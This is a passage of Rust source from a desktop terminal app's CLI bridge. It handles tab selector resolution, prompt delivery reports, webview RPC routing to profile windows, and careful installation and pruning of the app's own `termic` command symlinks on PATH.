/// exact id match wins; a 1-based strip index and a case-insensitive
/// title/cli match are human conveniences resolving to it. Ambiguity
/// is an error listing the candidates, never a guess. `reach` decides
/// whether non-agent tabs resolve; see `TabReach`.
fn resolve_tab_selector(
    host: &dyn CliHost,
    task: &Task,
    selector: &str,
) -> Result<ResolvedTab, proto::ErrorBody> {
    resolve_tab_selector_with(host, task, selector, TabReach::AgentsOnly)
}

fn resolve_tab_selector_with(
    host: &dyn CliHost,
    task: &Task,
    selector: &str,
    reach: TabReach,
) -> Result<ResolvedTab, proto::ErrorBody> {
    let err = |code: ErrorCode, message: String| proto::ErrorBody { code, message, data: None };
    let gate = |index: Option<u32>, t: &TabAgentState, strip_len: usize| -> Result<ResolvedTab, proto::ErrorBody> {
        let reachable = match reach {
            TabReach::AgentsOnly => t.kind == "agent",
            TabReach::AgentsOrRunRead => t.kind == "agent" || t.kind == "run",
            TabReach::AnyStripTab | TabReach::AnyTab => true,
        };
        if !reachable {
            let what = match index {
                Some(i) => format!("tab [{i}] {}", t.title),
                None => format!("pane tab {}", t.title),
            };
            return Err(err(
                ErrorCode::Unsupported,
                format!(
                    "{what} is a {} tab; only agent tabs are reachable, the rest are write-only from the CLI (see `termic tab --help`)",
                    t.kind
                ),
            ));
        }
        Ok(ResolvedTab {
            id: t.id.clone(),
            cli: t.cli.clone(),
            title: t.title.clone(),
            is_default: t.is_default,
            kind: t.kind.clone(),
            strip_len,
        })
    };

    let snap = host.agent_cache().snapshot();
    let fresh = snap.age.is_some_and(|a| a <= CACHE_STALE_AFTER);
    let entry = snap.states.get(&task.id).filter(|_| fresh);
    let tabs = entry.map(|e| e.tab_states.clone()).filter(|t| !t.is_empty());
    let pane_tabs = entry.map(|e| e.pane_tab_states.clone()).unwrap_or_default();

    let from_pane = |selector: &str, strip_len: usize| -> Option<Result<ResolvedTab, proto::ErrorBody>> {
        let t = pane_tabs.iter().find(|t| t.id == selector)?;
        if reach == TabReach::AnyStripTab {
            return Some(Err(err(
                ErrorCode::Unsupported,
                "that tab lives in a split pane; close or rename it in the window".into(),
            )));
        }
        Some(gate(None, t, strip_len))
    };

    // An EXACT id resolved against the durable record (strip or split pane).
    // Used when there is no live snapshot yet AND when the snapshot is merely
    // BEHIND: `termic tab` prints an id the moment the tab exists, and the
    // webview's next report can be a second away, so `termic logs --tab <id>`
    // used to come back "no tab matches" for a tab the CLI had just handed out.
    // Index and title still need the live list and honestly cannot.
    let from_persisted = |selector: &str| -> Option<Result<ResolvedTab, proto::ErrorBody>> {
        let pt = task
            .persisted_tabs
            .iter()
            .find(|p| p.id == selector)?;
        if pt.pane_leaf_id.is_some() && reach == TabReach::AnyStripTab {
            return Some(Err(err(
                ErrorCode::Unsupported,
                "that tab lives in a split pane; close or rename it in the window".into(),
            )));
        }
        {
            let terminal_kind = pt.cli == "custom"
                || pt.cli == "shell"
                || pt.run_member.is_some()
                || host.agents().iter().any(|a| a.id == pt.cli && a.kind == "terminal");
            let run_read = reach == TabReach::AgentsOrRunRead && pt.run_member.is_some();
            if terminal_kind && !matches!(reach, TabReach::AnyStripTab | TabReach::AnyTab) && !run_read {
                return Some(Err(err(
                    ErrorCode::Unsupported,
                    "that tab is not an agent tab; only agent tabs are reachable, the rest are write-only from the CLI".into(),
                )));
            }
            return Some(Ok(ResolvedTab {
                id: pt.id.clone(),
                cli: pt.cli.clone(),
                // The durable record's label, falling back to the cli id
                // the way the strip does before an agent titles itself.
                title: pt.title.clone().unwrap_or_else(|| pt.cli.clone()),
                is_default: pt.is_default,
                // The durable record has no kind field, so reconstruct
                // the SAME four values the live snapshot reports
                // (cliAgentState.ts computeTabState). Collapsing every
                // non-agent to "terminal" would make the two resolution
                // paths disagree about the same tab, and `tab_kind` is a
                // documented four-value contract a script can branch on.
                kind: if pt.run_member.is_some() {
                    "run".into()
                } else if pt.cli == "shell" {
                    "shell".into()
                } else if terminal_kind {
                    "terminal".into()
                } else {
                    "agent".into()
                },
                // No live strip to count.
                strip_len: 0,
            }));
        }
    };

    let Some(tabs) = tabs else {
        if let Some(r) = from_pane(selector, 0) {
            return r;
        }
        if let Some(r) = from_persisted(selector) {
            return r;
        }
        return Err(err(
            ErrorCode::Internal,
            "the Termic UI has not reported this task's tabs yet; rerun in a moment, or pass the tab id".into(),
        ));
    };

    // 1. The identity itself (strip first, then split panes).
    if let Some((i, t)) = tabs.iter().enumerate().find(|(_, t)| t.id == selector) {
        return gate(Some(i as u32 + 1), t, tabs.len());
    }
    if let Some(r) = from_pane(selector, tabs.len()) {
        return r;
    }
    // 1b. An id the live snapshot has not caught up with yet. The snapshot is
    // "fresh" by age but is still whatever the webview last reported, so a tab
    // created a moment ago is absent from it while being perfectly real on
    // disk. Only exact ids take this path, so it cannot invent an index or a
    // title that the strip does not have.
    if let Some(r) = from_persisted(selector) {
        return r;
    }
    // 2. A 1-based strip index (`status` prints the same numbering).
    if let Ok(n) = selector.parse::<usize>() {
        if n == 0 || n > tabs.len() {
            return Err(err(
                ErrorCode::NotFound,
                format!(
                    "tab {n} does not exist; the task has {} tab{} (see `termic status`)",
                    tabs.len(),
                    if tabs.len() == 1 { "" } else { "s" }
                ),
            ));
        }
        return gate(Some(n as u32), &tabs[n - 1], tabs.len());
    }
    // 3. Title or cli id, case-insensitive. Titles are agent-authored
    // and drift mid-turn, so they are a convenience, not the identity.
    let sel = selector.to_lowercase();
    let matches: Vec<(usize, &TabAgentState)> = tabs
        .iter()
        .enumerate()
        .filter(|(_, t)| t.title.to_lowercase() == sel || t.cli.to_lowercase() == sel)
        .collect();
    match matches.as_slice() {
        [] => Err(err(
            ErrorCode::NotFound,
            format!(
                "no tab matches \"{selector}\"; the task's tabs: {} (see `termic status`)",
                tabs.iter()
                    .enumerate()
                    .map(|(i, t)| format!("[{}] {}", i + 1, t.title))
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        )),
        [(i, t)] => gate(Some(*i as u32 + 1), t, tabs.len()),
        many => Err(err(
            ErrorCode::Ambiguous,
            format!(
                "\"{selector}\" matches more than one tab: {}; use the index or the tab id",
                many.iter()
                    .map(|(i, t)| format!("[{}] {} (id {})", i + 1, t.title, t.id))
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        )),
    }
}

// ───────────────────────── prompt delivery reports ───────────────────

/// Delivery confirmations for CLI-injected prompts. The webview's
/// injection path reports delivered/failed per prompt id; `new --wait`
/// blocks on the report because the injection recipe itself can die
/// silently (a webview reload during the settle window drops the timer
/// chain while the Rust-owned PTY survives idle - exit 0 must mean
/// CONFIRMED delivery, docs/plans/cli.md Phase 1).
pub(crate) struct PromptReports {
    inner: Mutex<PromptReportsInner>,
}

#[derive(Default)]
struct PromptReportsInner {
    /// Ids a server thread is (or will be) waiting on. Reports for
    /// unknown ids are dropped, so a late or forged report can never
    /// accumulate state. Waiters poll `try_take` on their existing
    /// watch cadence, so no condvar is needed here.
    expected: HashSet<String>,
    results: HashMap<String, Result<(), String>>,
}

impl PromptReports {
    pub(crate) fn new() -> Self {
        PromptReports { inner: Mutex::new(PromptReportsInner::default()) }
    }

    /// Register interest BEFORE the webview learns the id, so a fast
    /// report can never race past the waiter.
    pub(crate) fn expect(&self, id: &str) {
        self.inner.lock().unwrap().expected.insert(id.to_string());
    }

    /// Drop interest without waiting (error paths, waiter give-up).
    pub(crate) fn forget(&self, id: &str) {
        let mut inner = self.inner.lock().unwrap();
        inner.expected.remove(id);
        inner.results.remove(id);
    }

    pub(crate) fn resolve(&self, id: &str, result: Result<(), String>) {
        let mut inner = self.inner.lock().unwrap();
        if !inner.expected.contains(id) {
            return;
        }
        inner.results.insert(id.to_string(), result);
    }

    /// Non-blocking probe; unregisters the id when a report is taken.
    fn try_take(&self, id: &str) -> Option<Result<(), String>> {
        let mut inner = self.inner.lock().unwrap();
        let r = inner.results.remove(id);
        if r.is_some() {
            inner.expected.remove(id);
        }
        r
    }
}

fn global_prompt_reports() -> &'static PromptReports {
    static REPORTS: OnceLock<PromptReports> = OnceLock::new();
    REPORTS.get_or_init(PromptReports::new)
}

/// Webview callback: delivery outcome for one injected prompt.
#[tauri::command]
pub fn cli_prompt_report(id: String, ok: bool, error: Option<String>) {
    let result = if ok {
        Ok(())
    } else {
        Err(error.unwrap_or_else(|| "prompt injection failed".into()))
    };
    global_prompt_reports().resolve(&id, result);
}

// ───────────────────────────── webview RPC ───────────────────────────

/// One-way readiness latch: set when the webview's RPC listener has
/// registered (`cli_rpc_ready`). Tauri events are NOT queued for future
/// listeners, so an RPC emitted during app cold-launch (socket binds in
/// setup(), React mounts seconds later) would vanish and the request
/// would burn its whole timeout. Every RPC waits on this first.
pub(crate) struct ReadyLatch {
    inner: Mutex<bool>,
    cv: Condvar,
}

impl ReadyLatch {
    pub(crate) fn new() -> Self {
        ReadyLatch { inner: Mutex::new(false), cv: Condvar::new() }
    }
    pub(crate) fn set(&self) {
        *self.inner.lock().unwrap() = true;
        self.cv.notify_all();
    }
    /// True once set; false if `timeout` passes first.
    pub(crate) fn wait(&self, timeout: Duration) -> bool {
        let deadline = Instant::now() + timeout;
        let mut ready = self.inner.lock().unwrap();
        while !*ready {
            let now = Instant::now();
            if now >= deadline {
                return false;
            }
            ready = self
                .cv
                .wait_timeout(ready, deadline - now)
                .unwrap_or_else(|p| p.into_inner())
                .0;
        }
        true
    }
}

/// Per WINDOW readiness, beside the app-wide latch: the labels whose RPC
/// listener has registered. The latch answers "has any webview booted"; a
/// profile window opened on the spot for a paired computer's request
/// (`PEER_ORIGIN`) boots seconds after the latch was set, and an event
/// emitted into it before its listener exists is dropped, not queued.
fn ready_labels() -> &'static (Mutex<std::collections::HashSet<String>>, Condvar) {
    static L: OnceLock<(Mutex<std::collections::HashSet<String>>, Condvar)> = OnceLock::new();
    L.get_or_init(|| (Mutex::new(std::collections::HashSet::new()), Condvar::new()))
}

/// A window about to be (re)built is not ready, whatever it was before.
pub(crate) fn forget_ready(label: &str) {
    ready_labels().0.lock().unwrap().remove(label);
}

/// Wait until `label`'s webview has registered its RPC listener.
fn wait_label_ready(label: &str, timeout: Duration) -> bool {
    let (m, cv) = ready_labels();
    let deadline = Instant::now() + timeout;
    let mut set = m.lock().unwrap();
    while !set.contains(label) {
        let now = Instant::now();
        if now >= deadline {
            return false;
        }
        set = cv.wait_timeout(set, deadline - now).unwrap_or_else(|p| p.into_inner()).0;
    }
    true
}

thread_local! {
    /// Set while a PAIRED COMPUTER's request is being handled (peers.rs).
    /// Such work must never run where the person cannot see it: before its
    /// RPC reaches a profile window, that window is opened if it was hidden
    /// or closed (`crate::reveal_profile_window`). A paired machine named a
    /// project that lived in a profile whose window was closed, and its task
    /// ran there unseen; requests are deliberately NOT confined to one
    /// profile, so this is what keeps them visible.
    static PEER_ORIGIN: std::cell::Cell<bool> = const { std::cell::Cell::new(false) };
}

/// Run `f` as the handling of a paired computer's request.
pub(crate) fn with_peer_origin<R>(f: impl FnOnce() -> R) -> R {
    PEER_ORIGIN.with(|c| c.set(true));
    let out = f();
    PEER_ORIGIN.with(|c| c.set(false));
    out
}

fn webview_ready() -> &'static ReadyLatch {
    static READY: OnceLock<ReadyLatch> = OnceLock::new();
    READY.get_or_init(ReadyLatch::new)
}

/// How long an RPC waits for the webview listener before emitting
/// anyway (30s in production: cold app launch + React mount; the
/// emit-anyway fallback preserves the old timeout behavior if the
/// ready signal ever goes missing).
const WEBVIEW_READY_TIMEOUT: Duration =
    Duration::from_millis(if cfg!(test) { 50 } else { 30_000 });

/// Invoked by src/lib/cliRpc.ts once its `cli-rpc://request` listener
/// is registered. Idempotent; a webview reload re-invokes it.
#[tauri::command]
pub fn cli_rpc_ready(window: tauri::Window) {
    webview_ready().set();
    let (m, cv) = ready_labels();
    m.lock().unwrap().insert(window.label().to_string());
    cv.notify_all();
}

enum RpcMsg {
    /// Intermediate progress from a streaming handler (raw value JSON).
    Progress(String),
    /// The handler's final `{ok, value|error}` envelope.
    Result(String),
}

/// Pending RPCs: correlation id -> channel the socket thread blocks on.
/// Unbounded senders: `cli_rpc_result` / `cli_rpc_progress` run on the
/// IPC thread and must NEVER block (docs/ipc.md).
fn pending() -> &'static Mutex<HashMap<String, mpsc::Sender<RpcMsg>>> {
    static PENDING: OnceLock<Mutex<HashMap<String, mpsc::Sender<RpcMsg>>>> = OnceLock::new();
    PENDING.get_or_init(|| Mutex::new(HashMap::new()))
}

/// Progress signal for a streaming RPC: either a payload from the
/// webview handler or an idle tick (about every `HEARTBEAT_EVERY` of
/// silence) the caller can use to keep its socket stream alive.
pub(crate) enum RpcProgress {
    Value(serde_json::Value),
    Idle,
}

fn webview_rpc(
    app: &tauri::AppHandle,
    method: &str,
    params: serde_json::Value,
    timeout: Duration,
) -> Result<serde_json::Value, String> {
    webview_rpc_stream(app, method, params, timeout, &mut |_| {})
}

/// Emit a typed request into the webview and block for the final
/// result, forwarding progress payloads (and idle ticks) to
/// Which profile window should serve this RPC.
///
/// Every request that names a subject carries it as `taskId` or `projectId`,
/// and both resolve to a profile through the record. A request that names
/// nothing (`list_agents`, `list_prompts`) goes to the most recently focused
/// open window, which is decision 4's rule and the only answer available when
/// there is no subject to derive one from.
fn rpc_target_label(app: &tauri::AppHandle, params: &serde_json::Value) -> String {
    // An explicit --profile wins over everything: the user named the window.
    if let Some(label) = REQUESTED_PROFILE.with(|c| c.borrow().clone()) {
        return label;
    }
    if let Some(id) = params.get("taskId").and_then(|v| v.as_str()) {
        if let Some(label) = crate::window_for_task(id) {
            return label;
        }
    }
    if let Some(id) = params.get("projectId").and_then(|v| v.as_str()) {
        if let Some(label) = crate::window_for_project(id) {
            return label;
        }
    }
    crate::most_recent_profile_label(app)
}

/// `on_progress`.
fn webview_rpc_stream(
    app: &tauri::AppHandle,
    method: &str,
    params: serde_json::Value,
    timeout: Duration,
    on_progress: &mut dyn FnMut(RpcProgress),
) -> Result<serde_json::Value, String> {
    // Cold-launch guard: don't emit into a webview that has no listener
    // yet (the event would be dropped, not queued). Heartbeat THROUGH
    // the wait: a slow webview boot must not starve a streaming client
    // whose read timeout (30s) equals this latch budget. If the latch
    // never sets, fall through and let the normal timeout produce the
    // error.
    let ready_deadline = Instant::now() + WEBVIEW_READY_TIMEOUT;
    loop {
        let remaining = ready_deadline.saturating_duration_since(Instant::now());
        if webview_ready().wait(HEARTBEAT_EVERY.min(remaining)) || remaining.is_zero() {
            break;
        }
        on_progress(RpcProgress::Idle);
    }
    let id = uuid::Uuid::new_v4().simple().to_string();
    let (tx, rx) = mpsc::channel::<RpcMsg>();
    pending().lock().unwrap().insert(id.clone(), tx);
    let target = rpc_target_label(app, &params);
    // A paired computer's work is shown, not run in a hidden window.
    if PEER_ORIGIN.with(|c| c.get()) && crate::reveal_profile_window(app, &target) {
        let _ = wait_label_ready(&target, WEBVIEW_READY_TIMEOUT);
    }
    let payload = serde_json::json!({ "id": id, "method": method, "params": params });
    // emit_to, not emit: with one window per profile a broadcast means EVERY
    // profile's webview handles the request and answers it, so the client gets
    // N replies to a request only one of them could serve.
    if let Err(e) = app.emit_to(&target, "cli-rpc://request", payload) {
        pending().lock().unwrap().remove(&id);
        return Err(format!("emit failed: {e}"));
    }
    let deadline = Instant::now() + timeout;
    let mut idle_since = Instant::now();
    loop {
        let now = Instant::now();
        if now >= deadline {
            pending().lock().unwrap().remove(&id);
            return Err(format!("the Termic UI did not answer within {}ms", timeout.as_millis()));
        }
        let slice = CV_SLICE.min(deadline - now);
        match rx.recv_timeout(slice) {
            Ok(RpcMsg::Progress(raw)) => {
                idle_since = Instant::now();
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(&raw) {
                    on_progress(RpcProgress::Value(v));
                }
            }
            Ok(RpcMsg::Result(raw)) => {
                pending().lock().unwrap().remove(&id);
                let v: serde_json::Value =
                    serde_json::from_str(&raw).map_err(|e| format!("bad rpc payload: {e}"))?;
                if v.get("ok").and_then(|b| b.as_bool()) == Some(true) {
                    return Ok(v.get("value").cloned().unwrap_or(serde_json::Value::Null));
                }
                return Err(v
                    .get("error")
                    .and_then(|e| e.as_str())
                    .unwrap_or("webview handler failed")
                    .to_string());
            }
            Err(mpsc::RecvTimeoutError::Timeout) => {
                if idle_since.elapsed() >= HEARTBEAT_EVERY {
                    idle_since = Instant::now();
                    on_progress(RpcProgress::Idle);
                }
            }
            Err(mpsc::RecvTimeoutError::Disconnected) => {
                pending().lock().unwrap().remove(&id);
                return Err("rpc channel closed".into());
            }
        }
    }
}

/// Callback target for the frontend RPC registry (src/lib/cliRpc.ts).
/// Unknown ids are ignored, so nothing can be injected into a request
/// that is not currently waiting.
#[tauri::command]
pub fn cli_rpc_result(id: String, payload: String) -> Result<(), String> {
    if let Some(tx) = pending().lock().unwrap().remove(&id) {
        let _ = tx.send(RpcMsg::Result(payload));
    }
    Ok(())
}

/// Intermediate progress for a streaming RPC (`new_task` setup output).
/// The pending entry stays registered until the result lands.
#[tauri::command]
pub fn cli_rpc_progress(id: String, payload: String) -> Result<(), String> {
    if let Some(tx) = pending().lock().unwrap().get(&id) {
        let _ = tx.send(RpcMsg::Progress(payload));
    }
    Ok(())
}

// ───────────────────────────── PATH install ──────────────────────────

/// Where the bundled sidecar lives: next to the app binary
/// (Contents/MacOS/termic-cli in a bundle, target/<profile>/termic-cli
/// in dev, both placed by tauri's externalBin machinery).
///
/// A Linux AppImage is the exception, and gets a COPY at a stable path
/// instead: see `appimage_cli_path`.
pub(crate) fn bundled_cli_path() -> Result<PathBuf, String> {
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    let dir = exe.parent().ok_or("app binary has no parent dir")?;
    let p = dir.join(format!("termic-cli{}", std::env::consts::EXE_SUFFIX));
    if !p.is_file() {
        return Err(format!("the termic-cli binary was not found at {}", p.display()));
    }
    Ok(appimage_cli_path(&p).unwrap_or(p))
}

/// Inside an AppImage the sidecar lives in the image's mount,
/// `/tmp/.mount_TermicXXXXXX/usr/bin/termic-cli`, which exists only while
/// the app runs and has a different name on every launch. A `termic` on PATH
/// linked there was a dead link the moment the app quit ("No such file or
/// directory" where "Termic is not running" was meant), and so was the
/// `$TERMIC_CLI` an agent had been handed if it outlived the app.
///
/// So the sidecar is copied once per launch to `<data dir>/bin/termic-cli`
/// and THAT is what gets linked and exported. It is self-contained (libc and
/// libgcc only), so it runs fine outside the image. Keeping the basename
/// `termic-cli` is deliberate: `replaceable` recognises our links by it.
///
/// `None` anywhere else, and on any failure: the bundled path still works
/// for as long as this process lives, which is no worse than before.
fn appimage_cli_path(bundled: &Path) -> Option<PathBuf> {
    static STABLE: std::sync::OnceLock<Option<PathBuf>> = std::sync::OnceLock::new();
    STABLE
        .get_or_init(|| {
            crate::linux_desktop::appimage_path()?;
            let dir = crate::global_dir().ok()?.join("bin");
            match copy_if_changed(bundled, &dir.join("termic-cli")) {
                Ok(dst) => Some(dst),
                Err(e) => {
                    dlog(&format!("[cli] could not keep a copy of the sidecar outside the AppImage: {e}"));
                    None
                }
            }
        })
        .clone()
}

/// Make `dst` a copy of `src`, touching nothing when it already is one.
///
/// Compared by content, not by size and time: `fs::copy` does not keep the
/// modified time on Linux, so a stamp would say "changed" on every launch.
/// Replaced by rename, because an agent parked in `termic wait` is executing
/// the old file, which cannot be written to ("Text file busy") and can be
/// renamed over.
fn copy_if_changed(src: &Path, dst: &Path) -> std::io::Result<PathBuf> {
    let want = std::fs::read(src)?;
    if std::fs::read(dst).is_ok_and(|have| have == want) {
        return Ok(dst.to_path_buf());
    }
    if let Some(dir) = dst.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = dst.with_extension("new");
    std::fs::write(&tmp, &want)?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&tmp, std::fs::Permissions::from_mode(0o755))?;
    }
    std::fs::rename(&tmp, dst).inspect_err(|_| {
        let _ = std::fs::remove_file(&tmp);
    })?;
    Ok(dst.to_path_buf())
}

/// The command name to install on PATH. There is ONE release command,
/// `termic`, for BOTH the shipped app and `make local`:
///   - debug build -> `termic-dev` (its own termic_dev data dir + socket)
///   - release     -> `termic`     (shipped app AND beta bundle)
///
/// The beta used to install a `termic-beta` twin, which was a name and
/// nothing else. Both release flavors share the data dir, therefore the
/// control socket, therefore the single instance that owns it, so the
/// two symlinks pointed at the same binary talking to the same socket:
/// `termic-beta` drove the shipped app whenever the shipped app was the
/// one running, while its name promised otherwise. One command that
/// reaches whichever release app is up is the honest version of what the
/// pair already did. Debug keeps its own name because `termic_dev` is a
/// genuinely separate data dir and socket.
///
/// The on-disk sidecar is always `termic-cli`; only the LINK name varies,
/// so `replaceable` still recognizes our links by their target basename.
fn install_name() -> &'static str {
    if cfg!(debug_assertions) {
        "termic-dev"
    } else {
        "termic"
    }
}

/// Command names we used to install and no longer do. A leftover link
/// keeps resolving (it points at a real `termic-cli`), so muscle memory
/// still runs it and it still appears to work, which is exactly the
/// ambiguity the unification removes: prune it on every install.
///
/// Best-effort. A `/usr/local/bin` entry we cannot unlink without an
/// admin prompt is left alone rather than nagging for a password to
/// delete something harmless.
const LEGACY_NAMES: &[&str] = &["termic-beta"];

fn prune_legacy_links() {
    // Release only. Every legacy name is a RELEASE name, and a debug
    // build must not reach across the dev/release boundary and delete
    // the user's real command - `npm run tauri:dev` and `make e2e` run
    // this code too. Same carve-out as `another_instance_running` and
    // the `APP_DIR` split: dev never touches release state.
    if cfg!(debug_assertions) {
        return;
    }
    for name in LEGACY_NAMES {
        for link in install_targets(name) {
            // `replaceable` is true for an ABSENT link too, so check
            // existence separately: we only ever remove a symlink of
            // ours that is really there.
            if std::fs::symlink_metadata(&link).is_ok() && replaceable(&link).unwrap_or(false) {
                let _ = std::fs::remove_file(&link);
            }
        }
    }
}

fn user_bin() -> Option<PathBuf> {
    // Windows: a directory of our own under the data dir. Never the app's
    // install dir, where `termic` would resolve to Termic.exe, and not a
    // shared one, because the command is a copy there and a copy carries
    // nothing that says whose it is (see `replaceable`).
    #[cfg(windows)]
    return crate::global_dir().ok().map(|d| d.join("bin"));
    #[cfg(not(windows))]
    {
        dirs::home_dir().map(|h| h.join(".local/bin"))
    }
}

/// The all-users location. On Windows it is ours alone, for the reason
/// `user_bin` gives.
fn system_bin() -> PathBuf {
    #[cfg(windows)]
    return PathBuf::from(std::env::var_os("ProgramFiles").unwrap_or_else(|| r"C:\Program Files".into()))
        .join("Termic")
        .join("bin");
    #[cfg(not(windows))]
    {
        PathBuf::from("/usr/local/bin")
    }
}

/// The file a command name is installed as: `termic.exe` on Windows.
fn command_file(name: &str) -> String {
    format!("{name}{}", std::env::consts::EXE_SUFFIX)
}

fn install_targets(name: &str) -> Vec<PathBuf> {
    let mut v = vec![system_bin().join(command_file(name))];
    if let Some(bin) = user_bin() {
        v.push(bin.join(command_file(name)));
    }
    v
}

/// Is `dir` on the user's LOGIN-SHELL PATH (not the app's launchd PATH)?
/// That is what a fresh terminal resolves commands against, so it is the
/// honest "will `termic` be found" check. Uses the same resolved PATH the
/// PTY spawn uses (shell_env), so the answer matches the real shell.
fn dir_on_login_path(dir: &Path) -> bool {
    let path = crate::shell_env::resolved_path();
    // Windows paths compare without case, and a trailing `\` is the same dir.
    #[cfg(windows)]
    let same = |p: &Path| {
        let norm = |p: &Path| p.to_string_lossy().trim_end_matches(['\\', '/']).to_ascii_lowercase();
        norm(p) == norm(dir)
    };
    #[cfg(not(windows))]
    let same = |p: &Path| p == dir;
    std::env::split_paths(&path).any(|p| same(&p))
}

/// A symlink we may replace: anything whose target basename is
/// `termic-cli` (a previous install, possibly from an older app path).
/// A real file or a foreign symlink is never touched.
fn replaceable(link: &Path) -> Result<bool, String> {
    match std::fs::symlink_metadata(link) {
        Err(_) => Ok(true), // absent
        Ok(md) if md.file_type().is_symlink() => {
            let target = std::fs::read_link(link).map_err(|e| e.to_string())?;
            Ok(target.file_name().is_some_and(|n| n == "termic-cli"))
        }
        // Windows installs a copy, into directories nothing else writes to
        // (`user_bin`, `system_bin`), so a file there is ours.
        Ok(md) if cfg!(windows) && md.is_file() => Ok(true),
        Ok(_) => Ok(false),
    }
}

/// Is the installed command already this app's sidecar? A link is when it
/// points at it. A Windows copy is when size and modified time match: the
/// copy keeps the source's time, so an updated app's sidecar differs.
fn up_to_date(link: &Path, src: &Path) -> bool {
    #[cfg(unix)]
    return std::fs::read_link(link).ok().as_deref() == Some(src);
    #[cfg(not(unix))]
    {
        let stamp = |p: &Path| std::fs::metadata(p).ok().map(|m| (m.len(), m.modified().ok()));
        stamp(link).is_some() && stamp(link) == stamp(src)
    }
}

/// Windows has no symlink an unprivileged process may create, so the
/// command is a COPY of the sidecar, refreshed by `reconcile_link` when an
/// update changes it. A running exe (an agent parked in `termic wait`)
/// cannot be overwritten or deleted, but it can be renamed, so the old one
/// is moved aside and the new one renamed into place.
#[cfg(not(unix))]
fn copy_replacing(src: &Path, dst: &Path) -> std::io::Result<()> {
    let (tmp, old) = (dst.with_extension("new"), dst.with_extension("old"));
    std::fs::copy(src, &tmp)?;
    let _ = std::fs::remove_file(&old);
    let _ = std::fs::rename(dst, &old);
    std::fs::rename(&tmp, dst).inspect_err(|_| {
        let _ = std::fs::remove_file(&tmp);
    })?;
    let _ = std::fs::remove_file(&old);
    Ok(())
}

fn symlink_replacing(src: &Path, link: &Path) -> std::io::Result<()> {
    #[cfg(not(unix))]
    return copy_replacing(src, link);
    #[cfg(unix)]
    {
        if std::fs::symlink_metadata(link).is_ok() {
            std::fs::remove_file(link)?;
        }
        std::os::unix::fs::symlink(src, link)
    }
}

/// Atomic replace: build the new link under a temp name in the SAME
/// directory, then rename over the old one.
///
/// `symlink_replacing` removes before it creates, so there is a window
/// where the command does not exist, and if the create then fails (an
/// unwritable /usr/local/bin) it never comes back. That is tolerable on
/// the explicit install path, where the user clicked a button and gets
/// the error. It is not tolerable on the silent launch reconcile, which
/// would delete a working `termic` and say nothing.
fn symlink_atomic(src: &Path, link: &Path) -> std::io::Result<()> {
    #[cfg(not(unix))]
    return copy_replacing(src, link);
    #[cfg(unix)]
    {
        let base = link.file_name().and_then(|n| n.to_str()).unwrap_or("termic");
        let tmp = link.with_file_name(format!(".{base}.{}.tmp", std::process::id()));
        let _ = std::fs::remove_file(&tmp);
        std::os::unix::fs::symlink(src, &tmp)?;
        std::fs::rename(&tmp, link).inspect_err(|_| {
            let _ = std::fs::remove_file(&tmp);
        })
    }
}

/// Find the links of OURS that exist right now, under the current name
/// and under every legacy name. Current name first, and within a name
/// /usr/local/bin before ~/.local/bin, so an explicit system-wide
/// install is what `reconcile_target` sees.
fn scan_installed(name: &str) -> (Option<PathBuf>, Vec<PathBuf>) {
    let mut installed: Option<PathBuf> = None;
    let mut legacy: Vec<PathBuf> = Vec::new();
    for n in std::iter::once(name).chain(LEGACY_NAMES.iter().copied()) {
        for link in install_targets(n) {
            // `replaceable` says yes to an ABSENT path too, so existence
            // is a separate check: we only ever act on a symlink of ours
            // that is really there.
            if std::fs::symlink_metadata(&link).is_err() {
                continue;
            }
            if !replaceable(&link).unwrap_or(false) {
                continue;
            }
            if n == name {
                installed.get_or_insert(link);
            } else {
                legacy.push(link);
            }
        }
    }
    (installed, legacy)
}

/// Where the current-name link belongs, or None to leave the filesystem
/// alone. Pure, so the two rules that matter are testable without a home
/// directory: an install keeps the DIRECTORY it is already in, and
/// nothing installed anywhere means nothing gets created.
fn reconcile_target(name: &str, installed: Option<PathBuf>, legacy: &[PathBuf]) -> Option<PathBuf> {
    // A legacy link and no current one: put the new name beside it. That
    // is the whole `termic-beta` -> `termic` migration.
    installed.or_else(|| legacy.first().map(|l| l.with_file_name(name)))
}

/// Keep an ALREADY-INSTALLED command in step with the app. Called once
/// per launch, off the main thread.
///
/// Three things drift, and every one of them fails silently:
///   1. the NAME changed. A `termic-beta` link predates both release
///      flavors unifying on `termic`; left alone it keeps working under
///      a name that lies about which app it reaches.
///   2. the bundle it points into was deleted, renamed or rebuilt
///      somewhere else, so the link dangles and the command is simply
///      "not found" with nothing to explain why.
///   3. the sidecar belongs to the OTHER release flavor and is older
///      than this app, so `hello` fails the protocol check even though
///      both sides are installed and healthy. Pointing the link at the
///      app you actually launched is the version that always matches,
///      and the two flavors are mutually exclusive anyway, so
///      last-launched-wins has no one to fight with.
///
/// Deliberately narrow: it only ever REWRITES a link of ours that is
/// already there, in the directory it is already in. An absent command
/// is absent on purpose (Settings installs on the enable click and
/// nowhere else, so that re-enabling cannot resurrect one you removed),
/// and anything that is not our symlink is never touched.
/// Install `termic` into `~/.local/bin` once, unprompted, on launch.
///
/// `cli_enabled` defaults to true, but for a long time the ONLY thing that
/// created the symlink was the Settings toggle's off->on transition. So a
/// fresh Mac rendered a toggle that already said on, above a hint that said
/// "On by default", and had no `termic` command anywhere. Reported from a
/// fresh install, where the only way to get a working command was the
/// system-wide button.
///
/// Deliberately the USER location and never `/usr/local/bin`: writing there
/// needs an admin prompt, and a launch must never raise one. System-wide stays
/// on the explicit button, where the user asked for it and can answer the
/// prompt. The tradeoff is that `~/.local/bin` is NOT on a stock macOS PATH
/// (`/etc/paths` ships `/usr/local/bin` and not this), so Settings still tells
/// the user when the command it just installed is not reachable yet.
///
/// Runs AT MOST ONCE per profile, gated on `cli_user_link_installed`, and the
/// marker is set even when the install fails. Retrying every launch would be
/// the same thing as "install whenever it is missing", and missing is exactly
/// what a user who deleted the link on purpose looks like. `reconcile_link`
/// keeps its own narrower contract: it repairs, it never creates.
/// Should the one-time auto-install run for these settings? Split out so the
/// three cases can be asserted without touching a real home directory.
fn should_auto_install(s: &crate::Settings) -> bool {
    s.cli_enabled && !s.cli_user_link_installed
}

fn auto_install_user_link() {
    // Release only, matching `reconcile_link`: `make cli-dev` installs
    // `termic-dev` by hand and a dev run must not second-guess it.
